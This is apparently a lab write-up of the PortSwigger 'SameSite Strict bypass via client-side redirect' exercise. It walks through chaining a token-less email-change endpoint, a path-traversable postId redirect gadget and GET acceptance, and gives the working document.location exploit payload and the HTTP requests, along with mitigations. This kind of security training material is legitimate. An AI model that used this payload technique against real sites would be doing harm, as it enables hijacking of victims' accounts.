# 001_en_samesite_strict_bypass_via_client_side_redirect.md

# 📘 PortSwigger Lab: SameSite Strict bypass via client-side redirect

<a id="top"></a>

🔗 **Official Lab:** https://portswigger.net/web-security/learning-paths/csrf/csrf-bypassing-samesite-restrictions-using-on-site-gadgets/csrf/bypassing-samesite-restrictions/lab-samesite-strict-bypass-via-client-side-redirect  
🎯 **Topic:** CSRF — bypassing SameSite=Strict via an on-site gadget (client-side redirect)  
🧪 **Difficulty:** Practitioner  
✅ **Status:** Solved  
🛠 **Tools:** Burp Suite (Proxy, Repeater), Exploit Server, Burp's built-in Chromium browser  
🔑 **Credentials:** `wiener:peter`

---

## 📑 Contents
- [001\_en\_samesite\_strict\_bypass\_via\_client\_side\_redirect.md](#001_en_samesite_strict_bypass_via_client_side_redirectmd)
- [📘 PortSwigger Lab: SameSite Strict bypass via client-side redirect](#-portswigger-lab-samesite-strict-bypass-via-client-side-redirect)
  - [📑 Contents](#-contents)
  - [🎯 Goal](#-goal)
  - [🧠 Short Theory](#-short-theory)
  - [🧩 Core Idea](#-core-idea)
  - [🗺 Attack Scheme](#-attack-scheme)
  - [🔍 Step 1 — Analyze the Change Email Function](#-step-1--analyze-the-change-email-function)
  - [🔍 Step 2 — Analyze SameSite Policy](#-step-2--analyze-samesite-policy)
  - [🔍 Step 3 — Identify the On-Site Gadget](#-step-3--identify-the-on-site-gadget)
  - [🔍 Step 4 — Control the Redirect Target](#-step-4--control-the-redirect-target)
  - [🔍 Step 5 — Bypass the SameSite Restrictions](#-step-5--bypass-the-samesite-restrictions)
  - [🔍 Step 6 — Craft the Final Exploit](#-step-6--craft-the-final-exploit)
  - [🔍 Step 7 — Deliver Exploit to Victim](#-step-7--deliver-exploit-to-victim)
  - [📨 Example Requests](#-example-requests)
  - [📥 Example Result](#-example-result)
  - [🧾 Complete Attack Chain](#-complete-attack-chain)
  - [🔬 Why the Attack Worked](#-why-the-attack-worked)
  - [🧠 Pentester Mindset](#-pentester-mindset)
  - [❌ Common Mistakes](#-common-mistakes)
  - [🛡 Mitigation](#-mitigation)
  - [✅ Checklist](#-checklist)
  - [🧾 Conclusion](#-conclusion)

---

<a id="goal"></a>
## 🎯 Goal
The change email function is vulnerable to CSRF. The session cookie is set with an **explicit SameSite=Strict** attribute, so it is never attached to cross-site requests. The task:

1. Use the exploit server to host an HTML page that performs a CSRF attack.
2. Change the victim's email address via CSRF.

<a id="theory"></a>
## 🧠 Short Theory
`SameSite=Strict` prevents the browser from attaching the cookie to **any** cross-site request — stricter than Lax, which still allows top-level GET navigations.

However, Strict only applies to requests the browser considers **cross-site**. If the target site hosts an **on-site gadget** — e.g. a client-side redirect that builds its target from attacker-controllable input — the malicious secondary request is issued **from a page on the target site itself**. As far as the browser is concerned, this is an ordinary same-site top-level navigation, so **all cookies are attached regardless of SameSite restrictions**.

Crucially, this works only with **client-side** redirects (JavaScript `location = ...`). **Server-side** redirects (HTTP 302) do not bypass SameSite: the browser remembers the original request was cross-site and still applies cookie restrictions to the redirect-following request.

<a id="idea"></a>
## 🧩 Core Idea
Chain three weaknesses:

1. **No CSRF token** on `POST /my-account/change-email`.
2. **SameSite=Strict** blocks cross-site requests — but only cross-*site* ones.
3. **On-site gadget:** `/post/comment/confirmation?postId=X` uses `commentConfirmationRedirect.js` to build a client-side redirect from the `postId` parameter. A path traversal (`postId=1/../../my-account/change-email?email=...`) makes the gadget issue a same-site GET to the email-change endpoint.

The victim's browser navigates: exploit page → gadget URL (cross-site, cookie-less — fine) → client-side redirect to `/my-account/change-email?...` (same-site, cookies attached) → email changed.

<a id="attack-scheme"></a>
## 🗺 Attack Scheme
1. **Recon:** Intercept `POST /my-account/change-email` — no unpredictable tokens.
2. **Analyze:** `POST /login` response sets the session cookie with explicit `SameSite=Strict`.
3. **Gadget:** Posting a comment redirects via `/post/comment/confirmation?postId=x`, handled client-side by imported JS; `postId` feeds the redirect target.
4. **Control test:** `?postId=foo` → redirects to `/post/foo`; `?postId=1/../../my-account` → lands on the account page.
5. **Method check:** The email-change endpoint also accepts GET → build the payload as a GET inside the redirect path.
6. **Exploit:** `document.location` to the gadget URL with a traversal + encoded query payload.
7. **Test & Deliver:** View exploit on yourself → email changed → Deliver to victim → solved.

<a id="step1"></a>
## 🔍 Step 1 — Analyze the Change Email Function
Logged in as `wiener:peter` in Burp's browser and changed the email address. In Proxy > HTTP history studied the request:

```http
POST /my-account/change-email HTTP/1.1
Host: LAB-ID.web-security-academy.net
Cookie: session=SESSION_WIENER
Content-Type: application/x-www-form-urlencoded

email=test@test.com
```

**No CSRF token or other unpredictable parameters** — potential CSRF if SameSite restrictions can be bypassed.

<a id="step2"></a>
## 🔍 Step 2 — Analyze SameSite Policy
Looked at the response to `POST /login`:

```http
Set-Cookie: session=SESSION_WIENER; SameSite=Strict
```

The server **explicitly sets `SameSite=Strict`** — the session cookie is never sent on cross-site requests. Classic CSRF (auto-submitting form, `document.location` directly to the endpoint) will not carry the cookie.

<a id="step3"></a>
## 🔍 Step 3 — Identify the On-Site Gadget
In the browser, went to a blog post and posted an arbitrary comment. Observed:

1. Initially sent to a confirmation page: `GET /post/comment/confirmation?postId=x`.
2. After a few seconds, automatically taken back to the blog post.

In Proxy history, found that this redirect is handled **client-side** by the imported JavaScript file `/resources/js/commentConfirmationRedirect.js`. Studying the JS showed it uses the **`postId` query parameter** to dynamically construct the redirect path.

<a id="step4"></a>
## 🔍 Step 4 — Control the Redirect Target
Copied the confirmation URL and visited it with an arbitrary `postId`:

```
/post/comment/confirmation?postId=foo
```

Observed the confirmation page render, then the client-side JS redirecting to `/post/foo` — the injected string lands in the redirect path.

Then injected a path traversal so the redirect target points to the account page:

```
/post/comment/confirmation?postId=1/../../my-account
```

The browser normalized the URL and successfully landed on the logged-in account page.

*Conclusion: `postId` can elicit a same-site GET request for an **arbitrary endpoint** on the target site.*

<a id="step5"></a>
## 🔍 Step 5 — Bypass the SameSite Restrictions
On the exploit server, created a script that induces the victim's browser to visit the gadget URL:

```html
<script>
    document.location = "https://LAB-ID.web-security-academy.net/post/comment/confirmation?postId=../my-account";
</script>
```

Stored and viewed the exploit. Observed that after the client-side redirect, the account page rendered **logged in**.

*Conclusion: the browser included the authenticated session cookie in the second (same-site) request, even though the initial navigation was initiated from an external site. SameSite=Strict bypassed.*

<a id="step6"></a>
## 🔍 Step 6 — Craft the Final Exploit
Sent `POST /my-account/change-email` to Repeater → right-click → **Change request method** → sent the equivalent GET. **Result: the endpoint accepts GET** for changing the email.

Since the gadget can only elicit a **GET navigation**, the exploit URL must encode the email-change request into the redirect path:

```html
<script>
    document.location = "https://LAB-ID.web-security-academy.net/post/comment/confirmation?postId=1/../../my-account/change-email?email=pwned%40web-security-academy.net%26submit=1";
</script>
```

Details:
- `postId=1/../../my-account/change-email` — path traversal to reach the endpoint.
- `?email=pwned%40web-security-academy.net` — the email parameter, `@` URL-encoded (`%40`).
- `%26submit=1` — the `&` is URL-encoded as `%26` so it stays **inside the `postId` parameter** of the initial gadget request and is not parsed as a separate parameter at that stage; the browser decodes it when the redirect constructs the final URL.
- `submit=1` — included as the endpoint apparently expects it alongside `email`.

Tested on yourself: the email address changed.

<a id="step7"></a>
## 🔍 Step 7 — Deliver Exploit to Victim
Changed the email address in the exploit so it doesn't match the current one, stored the exploit, and clicked "Deliver to victim". After a few seconds, the lab was solved.

<a id="requests"></a>
## 📨 Example Requests
**Legitimate request (Strict-protected)**
```http
POST /my-account/change-email HTTP/1.1
Host: LAB-ID.web-security-academy.net
Cookie: session=SESSION_VICTIM
Content-Type: application/x-www-form-urlencoded

email=attacker@web-security-academy.net
```

**The on-site gadget (client-side redirect)**
```http
GET /post/comment/confirmation?postId=1/../../my-account/change-email?email=pwned%40web-security-academy.net%26submit=1 HTTP/1.1
Host: LAB-ID.web-security-academy.net
```

**The secondary same-site request (cookies attached)**
```http
GET /my-account/change-email?email=pwned@web-security-academy.net&submit=1 HTTP/1.1
Host: LAB-ID.web-security-academy.net
Cookie: session=SESSION_VICTIM
```

<a id="response"></a>
## 📥 Example Result
**Recon**
- `POST /login` response → `Set-Cookie: session=...; SameSite=Strict` → no cookies on cross-site requests.

**Gadget Control Test**
- `?postId=foo` → client-side redirect to `/post/foo` (controlled).
- `?postId=1/../../my-account` → browser normalizes, lands on the account page.

**Method Check**
- `GET /my-account/change-email?email=...` → accepted (endpoint supports GET).

**Exploit**
- Cross-site navigation to the gadget → client-side redirect → same-site GET with session cookie → email changed.

<a id="attack-chain"></a>
## 🧾 Complete Attack Chain
1. Change email as wiener → confirm no CSRF token on `POST /my-account/change-email`.
2. Inspect `POST /login` response → explicit `SameSite=Strict`.
3. Post a comment → observe the client-side redirect via `/post/comment/confirmation?postId=x` and `/resources/js/commentConfirmationRedirect.js`.
4. Test `postId` control: `foo` → `/post/foo`; `1/../../my-account` → account page.
5. Repeater: Change request method → GET → endpoint accepts GET email change.
6. Exploit: `document.location` to `confirmation?postId=1/../../my-account/change-email?email=...%26submit=1`.
7. View exploit → test on yourself → email changed.
8. Fresh email → Deliver to victim → **Solved**.

<a id="breakdown"></a>
## 🔬 Why the Attack Worked
- **Strict only blocks cross-site requests:** the client-side redirect makes the malicious request a same-site top-level navigation from the target site's own page — cookie restrictions do not apply.
- **On-site gadget with attacker-controllable input:** `postId` feeds directly into the redirect path — path traversal turns the gadget into an arbitrary-endpoint launcher.
- **Client-side, not server-side:** a server-side 302 would preserve the cross-site context and keep SameSite restrictions; the JS redirect "re-births" the request as same-site.
- **GET-based state change:** the endpoint accepts GET, so the navigation-based gadget can carry the full attack payload (email + submit).
- **No CSRF token:** nothing else stands between the attacker and the action.

<a id="pentester"></a>
## 🧠 Pentester Mindset
1. **SameSite=Strict ≠ immunity:** look for on-site gadgets that issue secondary requests.
2. **Distinguish client-side vs server-side redirects:** only client-side (JS) redirects re-contextualize the request as same-site.
3. **Trace JS redirect logic:** imported scripts building URLs from query parameters (postId, next, url, returnTo) are prime gadget candidates.
4. **Path traversal in redirect params:** `../` in a path-building parameter lets you reach any endpoint, not just valid posts.
5. **Know the encoding rules:** nested query parameters need the inner `&` URL-encoded (`%26`) to survive the outer request intact.
6. **Check if the endpoint accepts GET:** if yes, navigation-based gadgets suffice; if no, hunt for method override or a POST-capable gadget.

<a id="mistakes"></a>
## ❌ Common Mistakes
- **Navigating directly to `/my-account/change-email?email=...` from the exploit page:** the initial request is cross-site — Strict strips the session cookie; the gadget redirect is mandatory.
- **Using a server-side redirect gadget:** the browser keeps cross-site context across 302s — the cookie stays blocked; must be a JS client-side redirect.
- **Forgetting `%26` before `submit=1`:** an unencoded `&` terminates the `postId` parameter of the initial gadget request — the payload breaks.
- **Forgetting `%40` for `@`:** or leaving `@` raw inside the `postId` path — can break parsing of the constructed URL.
- **Not testing `postId=1/../../my-account` first:** without confirming gadget control, debugging the full payload is guesswork.
- **Same email in test and final exploit:** use a fresh address for the victim.
- **Testing in a non-Chromium browser:** SameSite defaults/behaviors differ; use Burp's built-in Chromium as the victim does.

<a id="defense"></a>
## 🛡 Mitigation
- **CSRF tokens** on all state-changing requests — the primary defense; token-less endpoints fall to gadget chains.
- **Do not build redirect targets from raw user input** — validate `postId`/redirect parameters against a whitelist; reject traversal sequences.
- **Avoid client-side redirects driven by unvalidated parameters** — or constrain them to fixed, safe paths.
- **Explicit SameSite cookies** (keep Strict, but do not treat it as the sole defense).
- Check **Origin/Referer** headers for state-changing requests.
- Fix the **path traversal / open redirect** in the gadget — a controlled redirect is a vulnerability in itself.

<a id="checklist"></a>
## ✅ Checklist
- [ ] Confirmed: no CSRF token on POST /my-account/change-email
- [ ] Confirmed: session cookie explicitly SameSite=Strict
- [ ] Identified gadget: client-side redirect via /post/comment/confirmation?postId=x
- [ ] Confirmed postId controls the redirect path (foo → /post/foo)
- [ ] Confirmed traversal: postId=1/../../my-account → account page
- [ ] Confirmed endpoint accepts GET for email change
- [ ] Exploit: document.location → gadget URL with traversal + encoded query payload
- [ ] View exploit → tested on yourself → email changed
- [ ] Fresh, non-matching email in the final exploit
- [ ] Deliver to victim → lab solved
- [ ] Status: **Solved**

<a id="conclusion"></a>
## 🧾 Conclusion
The lab demonstrates that SameSite=Strict blocks only cross-site requests, not requests re-issued from the target site's own pages. An on-site gadget — a client-side redirect whose target is built from the attacker-controlled `postId` parameter — turns a cross-site visit into a same-site navigation carrying the victim's session. Combined with a GET-accessible, token-less email-change endpoint, this yields a full CSRF bypass. The key lesson: cookie restrictions are evaluated per-request, not per-chain — any same-site gadget that constructs requests from user input can silently inherit the victim's authentication.

⬆ [Back to top](#top)